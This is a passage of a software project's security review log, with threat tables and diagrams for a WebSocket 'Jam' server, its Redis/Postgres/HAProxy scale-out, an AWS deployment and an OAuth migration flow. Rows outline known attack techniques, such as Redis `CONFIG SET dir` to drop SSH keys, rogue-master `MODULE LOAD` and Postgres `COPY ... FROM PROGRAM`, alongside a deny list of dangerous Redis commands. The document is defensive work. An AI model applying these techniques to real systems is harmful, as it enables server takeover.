| Room enumeration (M10-03) | Medium | 128-bit join tokens separate from session ids; wrong token and unknown room are indistinguishable; per-IP buckets; link rotation | M10-03 |
| Handshake replay, cross-room signatures (M10-04) | High | Single-use 32-byte nonce, 10 s; signed input binds room, nonce and key; strict base64url | `fr01-03` handshake tests |
| permessage-deflate bombs (M10-05) | High | Compression off; never negotiated | M10-05 |
| Oversized frames and bodies (M10-06) | Medium | 16 KiB frames (1009) and bodies (413), 64 fragments | M10-06 |
| Message floods (M10-07) | Medium | Per-socket frame bucket (4008) before parsing; per-participant buckets with `retry_after_ms`; reactions aggregated | M10-07, FR-07/08 |
| Prototype pollution, type confusion (M10-08) | High | Closed schemas, own-keys validator, field-by-field copies, Maps | M10-08, `protocol.test.ts` |
| Malformed and binary frames (M10-09) | Low | Error after the handshake, close before it; binary closes 4002 | M10-09 |
| Slowloris (M10-10), header floods (M10-11) | Medium | headersTimeout 10 s, requestTimeout 15 s, 10 s socket handshake, heartbeat; 8 KiB headers (431), 64 headers | M10-10, M10-11 |
| Connection floods (M10-12), room spam (M10-13) | Medium | 20 sockets per IP, 5,000 total, 50 per room, 1,000 rooms; CreateRoom 5 then 1 per minute per IP | M10-12, M10-13 |
| Identity spoofing (M10-14) | Medium | Names cleaned, avatars only from YouTube image hosts (else dropped), channel-id shape. **Residual, accepted:** plain-name impersonation (ADR-0063) | M10-14 |
| Slow readers (M10-15) | Medium | Terminated past 1 MiB unsent | M10-15 |
| ReDoS (M10-16) | Medium | ws ≥ 7.4.6 fix; our patterns anchored, no quantified groups (checked at load); inputs capped first | `protocol.test.ts` |
| ws Ping flood (M10-17) | High | ws 8.23.0, `maxPendingAutoPongs: 8` | DEPENDENCIES.md |
| Unverifiable native binaries (M10-18) | High | uWebSockets.js rejected; 5 packages total, exact pins, lockfile, `ignore-scripts`, registry signatures verified | `npm audit signatures` |
| End-of-life runtime (M10-19) | High | Image on Node 26.13.1 LTS by digest; suite passes there. **Fixed 2026-11-27:** the local toolchain is Node 26.13.1 LTS too (signature-verified install, `tools\dev-shell.ps1`; docs/DEPENDENCIES.md); the suite passes there | Docker `test` stage |
| Trojan Source (M10-20) | Medium | Found in our own code (a tool wrote raw invisible characters for `\u` escapes), re-escaped; a test now fails on any | `source-hygiene.test.ts` |
| Seq gaps from sender-excluded broadcasts (M10-21) | Medium (resync storm) | Volatile broadcasts don't advance seq (ADR-0066); every test asserts gap-free streams | all integration tests |
| Kick evasion with a new key (M10-22) | Low | **Accepted:** key denylist plus link rotation | FR-14 tests |
| In-memory state, per-process timers (M10-23) | Low | **Accepted** for Phase 10; Phase 11 moves them to Redis | n/a |
| eval, new Function, computed require, dynamic import (M10-24) | Medium | None in `src` (own validator instead of ajv); ws native add-ons disabled before it loads | `source-hygiene.test.ts` |

**Container:** non-root (uid 1000), read-only root filesystem works, `--cap-drop ALL` and `no-new-privileges` in the guide, base pinned by digest, no npm/yarn/corepack in the runtime layer, no secrets in the image or the environment, `.dockerignore` allowlists only `server/jam` and `protocol/jam` (so `local/`, cookies and `.claude/` can never reach a layer).

**Logging:** JSON lines with ids, counts and codes only; never tokens, keys, signatures, names or chat text; strings truncated and stripped of control characters.

**Residual risk:** identity is self-asserted (names can be impersonated; the UI must say so). A determined attacker with many IPs can still spend the per-IP budgets; the operator's proxy or provider is the next layer. Everything a participant shares (name, chat, queue) is visible to everyone in the room and to whoever runs the server. Not yet done: `/security-review` plus a code review over the merged M10 (with the client half), and a re-check of every pin at the milestone merge.

### Visualizer mini pass (2026-11-27, UI polish, branch `ui/visualizer`)

**Scope:** the engine audio tap, `SpectrumAnalyzer`, `Engine::GetAudioSpectrum` (Engine API v12), `AudioVisualizer`, the visualizer and cover-backdrop QML, four new shaders, the visualizer settings and theme tokens, the `VisualizerBackground` skin component. No new network access, no new dependency (our own FFT), no new file I/O.

| Finding | Severity | Fix | Test |
|---|---|---|---|
| V-01: a skin could ship compiled shader bytecode (`.qsb`) for its own ShaderEffect, straight to the GPU driver | Low | Skin reading refuses `.qsb` files (the skin is invalid; consent can't override). Residual: a renamed file isn't detected by content; skins are consented code | `SkinsCantBringShadersAndCanOverrideTheVisualizer` |
| V-02: `visualizer.style` is concatenated into the shader URL | Info | Settings allowlist plus a QML allowlist that maps anything else to `aurora` | `EveryStyleCompilesAndDraws` (a traversal string) |
| V-03: the tap runs on the real-time audio thread | Info | Lock-free overwriting ring, no allocation, locks or logging, off when unused; overruns detected, never returned as data | `ConcurrentReadsAreNeverTornAndOverrunsAreReported` |
| V-04 (found at the merge into mainline): the measurement switch `YTM_DEV_NATIVE_ONLY=1` turns the WebView2 fallback off, so in a shipped build a signed-out or free user could keep native, ad-free playback (against ADR-0017, §8.1) | Medium | Compiled out when `YTM_RELEASE_BUILD` is ON (`YTM_RELEASE_BUILD_FLAG` on the app target, `#if` in `Main.cpp`), the same gate as `YTM_MCP_ALLOW_UNSIGNED_DEV`; ADR-0161 | Review only (a compile-time gate; no unit test) |

**Research applied:** GPU driver shader-compiler bugs reached through untrusted shader bytecode (the reason WebGL validates and translates shaders, and why skins don't get to bring any); music-player visualizer presets as code (Winamp/MilkDrop) as the precedent for keeping visual extensions built-in or consented; unbounded waits in audio callbacks (the reason the tap never waits for the reader).


### Default account and stable account keys, note (2026-11-27, plan 1.7.4)

**Scope:** `AccountListEntry::AccountKey`, `AccountDirectory` (`accounts.json`), `account.default_key`, the startup identity resolution, the Settings and account-menu controls, `ytm-cli accounts --set-default`. No new dependency, no new endpoint (the existing rate-limited accounts list, now once per signed-in start and once after sign-in).

| Concern | Measure | Test |
|---|---|---|
| Google user ids are personal identifiers | Never stored, logged or handed to QML: only the 16-hex SHA-256 prefix (`MakeAccountKey`) is kept. Invalid ids are counted as drift without values | `AccountKey.GoogleAndBrandRowsGetAKeyFromTheirUserIdAndPageId`, `AccountDirectory.RoundTripsAndDropsHostileRows` |
| `accounts.json` and `account.default_key` are hand-editable | Every row validated (`AccountIdentity::Make`, exactly 16 lower-case hex, no duplicate place or person, at most 64 rows, 64 KiB, depth 8); a broken file is the same as none; a bad default key is ignored by the bridge, the settings reader and the engine | `AccountDirectory.RoundTripsAndDropsHostileRows`, `LoadAndSaveThroughTheDataFolder`, `DefaultAccountIsSetByRowAndPersistedAsAKey` |
| Keys reaching file names | Only validated hex keys become a file suffix (`-<key>`), so no traversal through a hand-edited file | `AccountDirectory.FirstListMakesAuthUserZeroTheLegacyOwnerAndNamesTheOthersByKey` |
| Acting as an identity nobody chose | The default and the remembered account are only used if the fresh list offers them (listed, enabled); otherwise the 1.7.3 fallback as a whole. A failed list changes nothing | `StartIdentity.*` |
| A skin setting the default to an arbitrary account | QML sets it by row index only; the key never crosses the bridge | `DefaultAccountIsSetByRowAndPersistedAsAKey` |

**Residual risk:** the key is a stable pseudonym of the user inside the profile folder (same exposure as the page id already in settings.json). If Google reordered the session before this version first ran, the legacy files go to the new first account (ADR-0173).

### Page cache on disk, note (2026-11-28, UI polish, ADR-0181)

**Scope:** `PageCache` (`cache/pages<suffix>.json`), `Engine::GetCachedPage` (API v14), `ShelfPageFromJson`, the app's in-memory page copies (`ShelfPageModel`, `ArtistPageModel`) and `PageCacheInfo`. No new dependency, no new endpoint, no extra requests (the cache only removes requests: a copy younger than 3 minutes asks nothing).

| Concern | Measure | Test |
|---|---|---|
| One account seeing another's pages (a personal Home, subscribe states) | One file per identity with the library's suffix (ADR-0173), rebound on every switch with the memory copy dropped; a reply from before a switch is dropped by an epoch check; sign-in and sign-out clear and delete the bound file. The app's session copies are valid only while the engine's stamp for the page is the one they were saved with; artist copies are keyed by identity | `PageCache.IdentitiesNeverSeeEachOthersPages`, `AReplyFromBeforeASwitchIsDropped`, `ClearForgetsAndDeletesTheFile`, `TheSessionCopyKeepsContinuationsAndTheScrollPosition` |
| The file is untrusted (other processes of the user, a restored backup, corruption) | Size checked before reading (3 MB), `ParseJson` with depth 16, `version` 1, exact entry shape, at most 24 entries, 80 shelves a page and 400 items a shelf, keys at most 512 bytes; every field read type-checked; anything else drops the whole file (a miss). Strings still go to QML as `PlainText` only (`EveryQmlTextIsPlainText`) and art URLs through the thumbnail host allowlist | `PageCache.CorruptForeignOrOversizeFilesAreAMissNotACrash` |
| Secrets in the cache | It stores parsed `ShelfPage`s only: titles, art URLs, ids, continuation tokens and tracks' feedback tokens (the same class as `metadata.json`). No cookies, SAPISID or headers ever reach it; nothing is logged but keys and counts | review; `PageCache.RoundTripsThroughDisk` |
| Torn or link-redirected writes | `WriteFileAtomic` (SafeFs rules, M0-10), serialised by a writer mutex, on engine workers only | (AtomicFile tests) |
| Unbounded growth | 24 pages, 768 KB a page, 3 MB a file, oldest first | `PageCache.KeepsTheNewestPagesWithinItsBounds` |

**Residual risk:** the file is not encrypted, like `metadata.json`: someone who can read the user's profile can see what their Home recommended. Continuation tokens in it are opaque and expire.

**Albums and artists (2026-11-28, ADR-0211, API v19).** `DetailPageCache` (`cache/details<suffix>.json`) follows the same measures: per identity, rebound on every switch, epoch-checked writes, cleared on sign-in and sign-out; size checked before reading (4 MB), depth 16, `version` 1, exact entry shape, at most 48 albums and 24 artists, 1000 tracks an album, 40 shelves and 400 items a shelf, ids up to 256 bytes, every field read type-checked; atomic serialised writes on engine workers. It stores what the pages showed plus the subscribe button's params (an opaque InnerTube value the page already exposes), never cookies or headers. Tests: `DetailPageCache.*` (round trip, bounds, oversize entries and missing ids, a switch drops older writes and Clear deletes the file, the subscribe patch, every malformed shape, the startup wait), `EngineApi.CachedAlbumsAndArtistsComeBackAfterARestartPerIdentity`.

### M11: Jam scale-out (Redis, Postgres, HAProxy, observability), pass (2026-11-27)

**Scope:** `server/jam` Phase 11: the split roles (`roles.ts`, `gateway-main.ts`, `orchestrator-main.ts`, `persist-main.ts`), our RESP client (`src/redis/`), the Redis Bus and store, cluster coordination, persistence (`src/persist/`, `db/`), and `deploy/` (dev compose, production overlay, HAProxy, Redis/Sentinel ACLs, Prometheus, Grafana, Toxiproxy). New dependencies and images and their gate: DEPENDENCIES.md, "Phase 11". Findings M11-01 to M11-26 in `docs/security/findings.json`; design in ADR-0090 to ADR-0097. Nothing is deployed.

```mermaid
flowchart LR
    NET(("internet")) -- "443 TLS only" --> HA["HAProxy 3.2 LTS<br/>XFF replaced, per-source caps,<br/>no stats listener, no QUIC"]
    subgraph EDGE["edge network (internal)"]
        HA --> GW["gateways"] & OR["orchestrators"]
    end
    subgraph BACK["backend network (internal, no egress)"]
        GW & OR --> R[("Redis primary/replica<br/>ACL users, default off,<br/>no CONFIG/MODULE/SLAVEOF")]
        S["3 Sentinels<br/>own ACL users"] --> R
        PW["persist worker"] --> R
        PW -- "jam_writer: INSERT only" --> PG[("Postgres 18.7<br/>scram, per-role secrets")]
    end
    subgraph OBS["observability (internal)"]
        PR["Prometheus"] -. "scrape :9100" .-> GW & OR & PW
        GF["Grafana"] --> PR
    end
    PR & GF -. "127.0.0.1 / SSH only" .- ADMIN(("operator"))
```

**How comparable deployments have been attacked, and where we stand:**

| Attack seen in the wild | Our exposure | Finding |
|---|---|---|
| Internet-facing Redis without auth: `CONFIG SET dir` + `dbfilename` to drop SSH keys or cron jobs, rogue-master `SLAVEOF` + `MODULE LOAD` (P2PInfect, HeadCrab, Redigo) | Redis is never published and lives on a network with no egress; the default user is off; each client has an allowlist ACL with none of CONFIG, MODULE, SLAVEOF/REPLICAOF, DEBUG, KEYS, FLUSH\*, RESTORE; module and debug commands are disabled at startup | M11-01 |
| Lua sandbox escapes: RediShell (CVE-2025-49844, CVSS 10), CVE-2022-0543 | Redis 8.10.3 includes both fixes; only the app user may `EVAL`, and it sends a single fixed script | M11-02 |
| SSRF into Redis through gopher:// or CRLF-smuggled HTTP | The server fetches no client-supplied URL; Redis needs ACL auth and is unreachable from outside | M11-03 |
| CVE-2026-25243 (RESTORE, exploited), CVE-2026-81934 (TLS use-after-free) | Fixed in the pinned release; RESTORE is not allowed; Redis TLS is now on (M11-26), so the 8.10.3+ pin matters | M11-05, M11-06 |
| Exposed Postgres brute-forced, then `COPY ... FROM PROGRAM` (Kinsing, PG-Miner) | Not published; scram-sha-256; 32-byte per-role secrets; app roles are not superusers and lack `pg_execute_server_program` | M11-07 |
| SECURITY DEFINER `search_path` hijack (CVE-2018-1058) | The one definer function pins `search_path`, quotes identifiers with `format('%I')` and is executable by the writer only; CREATE is revoked from PUBLIC | M11-08 |
| The 52-CVE Postgres release of 2026-11-12 | Pinned 18.7 | M11-09 |
| SQL injection | Tagged templates only, `unsafe()` confined to the migration runner by a test, stream entries validated (an injection payload is acknowledged and dropped in a test) | M11-10 |
| Load-balancer request smuggling and QUIC DoS (CVE-2023-25725, CVE-2021-40346, CVE-2026-33555, CVE-2026-26080/26081) | HAProxy 3.2.27 LTS, QUIC never configured, ALPN `http/1.1` | M11-11 |
| Exposed HAProxy stats or runtime API | No stats listener; admin socket is a Unix socket inside the container | M11-12 |
| `X-Forwarded-For` spoofing to dodge rate limits | HAProxy deletes and replaces it; apps trust it only behind HAProxy | M11-13 |
| Exposed Grafana/Prometheus (CVE-2021-43798, anonymous dashboards, admin API) | Loopback or SSH only, admin password from a secret, anonymous off, no admin API, metric labels carry no identifiers | M11-14 |

**Review findings:** the per-IP socket cap multiplied with the number of gateways and is now enforced at HAProxy (M11-04); Toxiproxy's open API exists only in the chaos profile on loopback (M11-15); our RESP parser is bounded against a hostile endpoint (M11-17); every credential is a secret file and dev secrets are gitignored (M11-18); Redis holds token hashes only and Postgres holds counts and public video ids only, both asserted in tests (M11-19); app containers are read-only, capability-free and have no route out (M11-20); the drift endpoint is capped, authenticated and rate limited (M11-22); the dormant `tdigest` package's 2026 republish was diffed (M11-24).

**Accepted or planned:** Redis is inside the trust boundary (M11-16); roll-call reconstruction trusts gateways, which only vouch for verified hellos (M11-21); flags keep their last value while Redis is down (M11-23); Postgres TLS is off only on one host (M11-25).

**Fixed since the pass (2026-11-27):**

| Threat | Exposure | Fix / status | Test |
|---|---|---|---|
| Redis and Sentinel traffic in clear: Bus messages, room records, ACL passwords readable or alterable by anyone on the network path (M11-26) | Low (one private network until now) | **Fixed (ADR-0176):** our RESP client dials with node:tls (TLS 1.2+, CA verification always on, SNI and name or IP-SAN check, optional client certificate), for Redis and the Sentinels. On by default with `NODE_ENV=production`; plain TCP only when selected (local tests). Verification can be skipped only by `JAM_REDIS_TLS_INSECURE_SKIP_VERIFY=1`, which refuses to start in production; a production start also needs a Redis password. The stacks run Redis and the Sentinels TLS-only with client certificates and TLS replication; dev certificates come from our own generator (`deploy/make-tls.ts`), gitignored, with the CA key never written | `M11-26 config: *` (4), `M11-26 dial options: *`, `M11-26 dev PKI: *`, `M11-26 handshake: *` (unit, `test/unit/redis-tls.test.ts`); `TLS verification is never switched off in code` (source hygiene); `M11-26: our client speaks mutual TLS to a real Redis…`, `M11-26: a real TLS Redis refuses plain TCP, a missing client certificate, a foreign CA and a wrong name`, `M11-26: the split deployment … runs a room over TLS Redis` (`test/split/redis-tls.test.ts`, real Redis 8.10.3); dev stack: chaos `redis-kill` PASS and a 2,000-client load check over TLS |
| Rotating the link strands existing guests (M10-46) | Low (availability) | Fixed server side (ADR-0175); see the M10 (client) table | M10-46 tests |

**Not yet done:** `/security-review` and an independent code review of the Phase 11 diff, and the CVE re-check of every pin, at the M11 merge.

### M10 deploy: the Jam on AWS, pass (2026-11-28, plan 10.9)

**Scope:** the two production nodes (JAM_OPERATIONS.md, "Production: AWS"; ADR-0184 to ADR-0186): EC2, security groups, IAM role, S3 deploy bucket, `server/jam/deploy/aws/` (setup script, user data), Caddy and its certificates, and the client's built-in server list and Auto selection (`engine/*/Jam/JamServers`). Server code is unchanged since the M10/M11 passes.

```mermaid
flowchart LR
    NET(("internet")) -- "tcp 443 only (SG)" --> C["caddy, uid 1000, read-only,<br/>no caps, admin off"]
    C -- "jam-int, --internal" --> J["jam, uid 1000, read-only,<br/>no caps, no egress"]
    subgraph HOST["EC2 host (AL2023)"]
        C
        J
        IMDS["IMDSv2 only,<br/>hop limit 1"]
        SSM["SSM agent"]
    end
    J -. "blocked (no route)" .-x IMDS
    C -. "blocked (hop limit)" .-x IMDS
    SSM -- "tcp 443 out (SG)" --> AWS["SSM, S3 (one bucket, read)"]
    OP(("operator: console,<br/>signed in with MFA")) --> AWS
```

**How comparable deployments have been attacked, and where we stand:**

| Attack seen in the wild | Our exposure | Status |
|---|---|---|
| SSRF to the instance metadata service to steal role credentials (Capital One 2019; IMDSv1 abuse is still a top cloud finding) | IMDSv2 required (IMDSv1 answers 401, checked), hop limit 1 so containers can't reach it (checked from the Caddy container), and the Jam server fetches no client-supplied URL. The role can read one bucket of public-anyway build artifacts and register with SSM; it can't list other buckets, touch IAM or launch anything | Mitigated |
| Exposed Docker Engine API (tcp 2375/2376) taken over for cryptomining and backdoors (Kinsing, TeamTNT, Commando Cat, the 2025 Tor-based campaign that also locks out rivals) | The daemon listens only on its Unix socket (root:docker 0660), and the security group admits only 443 | Not exposed |
| SSH brute force or leaked keys on instances with `0.0.0.0/0` on port 22, then miners; mining with stolen IAM keys (AWS GuardDuty reports) | No port 22 in the security group, sshd disabled, no key pair, no IAM user or access key created; administration is SSM through the console session | Not exposed |
| Outbound abuse after a compromise (mining pools on odd ports, C2) | Outbound is tcp 443 only at the security group; the Jam container has no route out at all; memory, pid and CPU limits | Reduced |
| Cross-site WebSocket hijacking (2026: Nginx UI, Mailpit, Bokeh CVE-2026-21883) | The server checks `Origin` against an allowlist (empty: only native clients without `Origin`); a foreign Origin gets 403 (checked on both nodes). No cookies: tokens travel in frames | Not exposed |
| WebSocket fragment memory exhaustion in `ws` (CVE-2026-48779, CVE-2026-62389) | `ws` 8.23.0, past both fixes (8.21.0, 8.21.1); 16 KiB message cap; per-IP and total socket caps; Caddy read-header timeout 10 s | Fixed |
| Slowloris and idle-connection exhaustion | Caddy header timeout and idle timeout; the Jam server's own handshake (10 s) and request timeouts; the 20-sockets-per-IP cap works because Caddy's `X-Forwarded-For` reaches it | Mitigated |
| Spoofed `X-Forwarded-For` to dodge per-IP limits | Caddy replaces it for untrusted clients; the Jam port is not reachable except through Caddy | Mitigated |
| Supply chain: a tampered image on the way to the host | The image is built locally from the pinned Dockerfile, its tarball SHA-256 is checked on the host before `docker load`, setup.sh's SHA-256 is pinned in user data, Caddy is pulled by digest | Mitigated |
| A public S3 bucket leaking artifacts | Block public access on, ACLs off, SSE-S3, objects expire after 7 days; the artifacts contain no secrets anyway (the server has none) | Mitigated |
| Certificate mis-issuance or expiry | IP certificate, TLS-ALPN-01 on our own port 443; Caddy renews automatically (160-hour certificates); each node verifies the certificate it serves every 5 minutes (chain, IP name, days left) and CloudWatch emails when it is invalid or under 2 days from expiry (ADR-0187) | Mitigated, alerted |

**Alerting (2026-11-28, ADR-0187):** CloudWatch alarms email the owner through SNS (topic `unrecorded-jam-alerts` per region) when a node stops answering `/meta` from inside or from Route 53's checkers, its certificate fails verification or nears expiry, its health data stops, or an EC2 status check fails (system failures also trigger the EC2 recover action). New permission on the instance role `unrecorded-jam-node`: inline policy `unrecorded-jam-put-metrics` allowing only `cloudwatch:PutMetricData`, with `Condition: StringEquals cloudwatch:namespace = Unrecorded/Jam`, so a compromised node can at most write bogus values into its own namespace (it could fake "healthy" from inside; Route 53's outside checks still see the truth). The health-check unit runs as a systemd `DynamicUser` with no capabilities, `ProtectSystem=strict` and no home. The SNS topics are not KMS-encrypted (the AWS-managed SNS key can't be granted to CloudWatch, and alarm messages carry nothing secret: alarm names, states, the public IPs). The PC monitor (`tools/jam-monitor`) runs as the user with no admin rights, validates certificates normally and stores only server states in `local/jam-monitor/`.

**Logs and privacy:** the Jam server logs ids, counts and codes (checked on the node: `room.joined` with session and participant ids, `room.host_failover`), never IPs, tokens, names or chat. Caddy logs at WARN with no access log, so client IPs are not written to disk. Room links are still only shared by users; nothing about the servers changes who can join.

**Review findings, fixed during the pass:** sshd was running on the hosts although unreachable (now disabled by setup.sh); `setup.sh` kept no record of its inputs, so an update needed every value again (now `/etc/unrecorded-jam/node.env`, root-only).

**Open, accepted:**

- OS patches: reboots for kernel updates are manual (`dnf needs-restarting -r` through SSM). **Corrected 2026-12-10 (ADR-0237):** the `dnf-automatic` setup described here installed nothing, because AL2023 keeps `dnf` on the AMI's release and ships fixes only in newer releases. A daily timer now runs `dnf upgrade --releasever=latest --security`, at a different hour on each node. What that covers, and what it doesn't: only packages with an advisory in the latest release's repository metadata (a release whose advisories are missing, as happened with 2023.8.20250721, is not picked up; `JAM_OS_UPDATES=all` takes every update), no reboot, and only on a node where setup.sh has been run again since ADR-0237 (JAM_OPERATIONS.md, "OS updates").
- **Found 2026-12-10, fixed by ADR-0237:** Caddy's whole certificate folder, its private keys included, was mounted into the Jam container, and both containers ran as uid 1000. A compromised Jam process could therefore read the TLS key of the IP certificate. The Jam server needs only the certificates. It now runs as uid 10001 and mounts a root-owned folder of `openssl x509` copies of them, never Caddy's storage. The diagram above shows the state at the time of the pass.
- The deploy bucket name contains a mistyped account id; harmless, but don't read meaning into it.
- The built-in addresses are bare IPs: if an Elastic IP is ever released, a stranger could get the address and serve a valid certificate for it. **Since ADR-0190 (server authentication, below) builds that pin the server keys refuse such a server and send it nothing**; builds from before it still trust TLS alone and would talk to it. So: never release the Elastic IPs while pre-ADR-0190 builds are in use, and don't terminate the instances (their disks hold the only copies of the identity keys). Moving to a domain name is still the way to change addresses.

### M10 server authentication: the Jam servers prove their key, pass (2026-11-28, ADR-0190)

**Scope:** the server identity keys and their handling on the nodes (`server/jam/deploy/aws/setup.sh`), `server/jam/src/identity/ServerIdentity.ts`, the `/v1/server-auth` route and `server_auth` in the gateway, the new schemas, and on the client `engine/*/Jam/JamServerAuth`, the pre-flight and `AwaitProof` phase in `JamClient`, the certificate hash in `WinHttpJamTransport`, `jam.server_key`, and the server line in the Jam page. No new dependency (node:crypto, our own Ed25519, CNG, WinHTTP, openssl on the node from the OS).

```mermaid
flowchart LR
    APP["app (pinned keys)"] -- "1 nonce" --> X{"who answers at<br/>52.19.60.1?"}
    X -- "our node" --> OK["signature by the pinned key,<br/>over our nonce + the cert we got:<br/>verified, then hello"]
    X -- "new owner of the IP<br/>(valid LE certificate)" --> NO1["no pinned key:<br/>refused, nothing sent"]
    X -- "relay to our node<br/>(forwards the nonce)" --> NO2["signature valid, but the cert<br/>list isn't the relay's cert:<br/>refused, nothing sent"]
```

**How comparable handshakes have been attacked, and where we stand:**

| Attack seen in the wild or in the literature | Our exposure | Status |
|---|---|---|
| Takeover of released cloud IPs, then a valid certificate for them: studies of cloud IP reuse found hundreds of thousands of domains pointing at free cloud addresses, and in a reported case the new holder of an address got a Let's Encrypt certificate right away (SANS ISC "The Danger of IP Volatility", 2025; APNIC "stale DNS records"; Agwa on IP certificates). Let's Encrypt limits IP certificates to about 6 days, which bounds *our* old certificate but not the newcomer's fresh one, and other CAs issue IP certificates too | The client requires a signature by a key that exists only on our node's disk. A new IP owner can have any certificate it likes and still can't produce it. Old builds (before ADR-0190) remain exposed; the Elastic-IP rule above stays for them | Mitigated (new builds) |
| Relay ("man in the middle that forwards the challenge"): the attacker passes the client's nonce to the real server and the valid answer back. 2026 IETF analyses of attested TLS (draft-intra-handshake-fail, CVE-2026-33697) found relay attacks against every binding that didn't tie the proof to the client's own TLS channel | The server signs the SHA-256 of the certificates it serves; the client compares it with the certificate *it* got. A relay presents its own certificate, which isn't in the list, and can't present ours without Caddy's private key. Tested: a socket redirected to another server is refused (integration test `SocketRedirectedToAnImpostorIsRefusedBeforeHello`). Binding is by certificate, not TLS exporter (RFC 9266): WinHTTP exposes no exporter and Caddy terminates TLS; for an attacker who has neither our TLS key nor our identity key the two are equivalent | Mitigated |
| Downgrade to the unsigned path (Logjam/FREAK-style: the attacker makes both sides use the weaker mode; a signature that doesn't cover the negotiation doesn't help) | Whether to verify is decided by the client from its own pins, never from anything the server says: no capability flag in `/meta`, no "verification optional" answer. A pinned server that answers 404, closes 4001 or sends garbage is refused; there is no fallback to a plain hello (tested against the 0.2.0 image and a keyless 0.3.0) | Not exposed |
| Signature replay across sessions, rooms or contexts | Fresh 32-byte nonce from `BCryptGenRandom` per pre-flight and per socket; the signature covers the nonce, the context (`rest`/`ws`), the room id and the server id. Unit tests flip each one | Not exposed |
| Cross-protocol signature reuse (a signature made for one purpose accepted for another) | Distinct prefix `unrecorded-jam-server-auth-v1` vs the client's `unrecorded-jam-v1\nhello`; the server key signs nothing else; pure Ed25519 (no prehash), fields from fixed alphabets without the `\n` and `,` separators, so the encoding is unambiguous | Not exposed |
| Nonce reuse leaking the key (ECDSA: PS3, Android Bitcoin wallets) | Ed25519 nonces are deterministic (RFC 8032), so there is no per-signature randomness to repeat | Not exposed |
| Ed25519 "double public key" signing oracle (arXiv 2308.15009; ed25519-dalek CVE-2022-50237): an API that signs with a caller-supplied public key leaks the private key | The server signs with `node:crypto`'s `sign(null, data, privateKeyObject)`, which derives the public key from the private key; nothing caller-supplied reaches the key. Our C++ signer (ADR-0071) is never used by the server | Not exposed |
| Signing oracle abuse (making the server sign chosen data) | Anyone can get a signature over a nonce of their choice, but only in the fixed format with our id and our certificates; it is useful only to a client who chose that same random nonce. Rate limited by the REST bucket and one `server_auth` per socket | Accepted (by design) |
| Malleable or non-canonical signatures | `Ed25519::Verify` rejects S ≥ L; keys are compared as exact base64url strings against the pins, and decoding is canonical (re-encode check) | Not exposed |
| Key theft from the server | Private keys only on the node: root-only directory on the encrypted volume; the container sees only `current.pem`, read-only, and has no route out; `next.pem` is never mounted, so a container compromise can be answered with `--rotate-key` without breaking installed apps. No key in S3, logs, images or on the dev PC | Mitigated |
| TLS-inspecting proxies or antivirus (legitimate MITM) | They re-sign the TLS session, so the certificate isn't the one the server vouched for: built-in servers fail verification. Intended; documented in JAM_CLIENT_SYNC | Accepted |

**Review findings, fixed during the pass:**

- A pinned client must not take in anything the server says before it has proven its key: frames other than `challenge`, `server_proof` and `error` are now ignored before hello, and `welcome` counts only after our hello.
- The CreateRoom / ResolveJoin answers travel on other TLS connections than the pre-flight: their certificate is checked against the verified list too.
- A server that can't read its certificates would be refused by every client, silently: the in-node health check now requires a signed `/v1/server-auth` that lists the served certificate, so that state alarms as `service-down`.
- A configured but unreadable key file stops the server at startup instead of running unsigned.

**Live (2026-11-28):** both production nodes run with their own keys (fingerprints in JAM_OPERATIONS.md, "Server identity keys"); verified create and join on each, and a wrong pinned key refused on each, with `ytm-cli jam-client`. Local Docker run of the same image: right key verified, wrong key and a keyless container refused, unpinned clients still connect; the previous 0.2.0 image refuses `server_auth` and a pinned client stops there. Integration tests: 13/13 including the impostor-socket case.

**Open, accepted:** a lost disk loses both keys (that region is refused until an app update; the other carries the Jam); the custom-server key has no Settings field yet (`jam.server_key` is set in the settings file); builds from before ADR-0190 stay TLS-only.


### Migration and sync, pass (2026-11-28, ADR-0191 to ADR-0195)

**Scope:** `engine/*/Migration` (PKCE, the OAuth loopback listener, `SpotifyClient`, `SpotifyExport`, the matcher, the job, the sync), `HttpClient` PUT/DELETE, `MigrationBridge`, `MigratePage.qml`, the ExternalUrlGuard additions, settings `migration.*`.

```mermaid
flowchart LR
    B["System browser"] -- "1 authorize (PKCE S256, state)" --> SP["accounts.spotify.com"]
    SP -- "2 302 to 127.0.0.1:43821/callback?code&state" --> L["One-shot listener<br/>127.0.0.1 only, exclusive,<br/>state checked, 3 min"]
    L -- "3 code + verifier (no secret)" --> T["/api/token"]
    T -- "4 refresh token" --> K["spotify.key<br/>TPM over DPAPI"]
    K -. never .-> Q["QML / logs / snapshot"]
```

**How comparable software has been attacked, and where we stand:**

| Attack seen in the wild or in the literature | Our exposure | Status |
|---|---|---|
| Authorization-code interception on native apps (a malicious app registers the same redirect or listens first; the motivation for RFC 7636) | PKCE S256 with a fresh 48-byte verifier per sign-in; the code is useless without it; no client secret exists to steal | Mitigated |
| Loopback port squatting / hijack (RFC 8252 §8.3: another local process binds the redirect port and receives the code) | `SO_EXCLUSIVEADDRUSE` on the literal 127.0.0.1 while we listen; a process that holds the port first makes Bind fail visibly instead of us sharing it; and a squatter still lacks the verifier | Mitigated |
| CSRF / login injection through the redirect (an attacker's own code delivered to the victim's callback, linking the attacker's account) | `state` (32 random bytes) compared in constant time; a wrong or missing state is refused and doesn't end the wait; first occurrence of each parameter wins | Mitigated (tests: wrong state, strays, duplicates) |
| Localhost web servers in desktop apps reachable from any web page (Zoom 2019: a local server let any site start calls; DNS-rebinding attacks on local APIs) | The listener exists only during a sign-in (at most 3 minutes), serves one path, accepts one good request then closes; it performs no action other than handing the code to the waiting sign-in; it binds 127.0.0.1, not `localhost` | Mitigated |
| Reflected XSS / open redirect on OAuth callback pages | Fixed answer pages that echo nothing, `Content-Security-Policy: default-src 'none'`, `nosniff`, `no-store`, `no-referrer`; no redirect | Not exposed |
| Slowloris-style hold of the listener | 5 s and 8 KB per request, sequential accept; strays are answered and ignored without limit (ADR-0227), so only the 3-minute timeout ends the attempt | Mitigated |
| Infostealers lifting OAuth refresh tokens and app session files (Lumma, RedLine and others target Discord, Steam and browser token stores in plain or DPAPI-only files) | Refresh token sealed by `ApiKeyStore` (SecretProtector: TPM-wrapped over DPAPI where a TPM exists, ADR-0140); the access token only in memory; both wiped after use; never logged (`LogMigration` logs method and host only), never in `MigrationSnapshot` or QML; Disconnect deletes the file | Mitigated as far as a user-mode app can (malware running as the user can still call DPAPI/TPM) |
| Following attacker-controlled pagination links (SSRF-like: a `next` URL pointing elsewhere sends the bearer token to another host) | `next` is followed only when it starts with the API base; `Call` refuses any URL off `ApiBase`; redirects off | Mitigated (test) |
| Hostile `Retry-After` stalling a client forever | Waits at most 120 s (honouring the stop token), 3 retries; longer becomes RateLimited and the job pauses | Mitigated (test) |
